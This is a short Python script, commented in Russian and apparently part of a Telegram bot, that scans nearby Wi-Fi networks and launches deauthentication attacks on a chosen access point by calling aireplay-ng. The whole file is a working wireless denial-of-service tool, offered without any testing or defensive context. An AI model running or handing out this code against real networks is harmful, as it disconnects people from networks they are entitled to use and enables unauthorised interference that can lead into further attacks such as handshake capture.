#!/usr/bin/env python3
"""
Wi-Fi Deauth — отправка deauth-пакетов
"""
import subprocess
import time

def deauth(bssid, count=50, iface="wlan0"):
    """Отправка deauth-пакетов на BSSID"""
    try:
        cmd = ["sudo", "aireplay-ng", "-0", str(count), "-a", bssid, iface]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        return True, f"Deauth: {count} пакетов на {bssid}"
    except subprocess.TimeoutExpired:
        return True, f"Deauth запущен ({count} пакетов)"
    except FileNotFoundError:
        return False, "aireplay-ng не найден. Установи: sudo pacman -S aircrack-ng"
    except Exception as e:
        return False, f"Ошибка: {e}"

def scan_networks(iface="wlan0"):
    """Сканирование Wi-Fi сетей"""
    try:
        # Используем iwlist или nmcli
        result = subprocess.run(
            ["sudo", "iwlist", iface, "scan"],
            capture_output=True, text=True, timeout=15
        )
        if result.returncode != 0:
            # fallback на nmcli
            result = subprocess.run(
                ["nmcli", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY", "dev", "wifi", "list"],
                capture_output=True, text=True, timeout=10
            )
        return result.stdout[:2000]  # обрезаем, чтобы не спамить в Telegram
    except Exception as e:
        return f"Ошибка сканирования: {e}"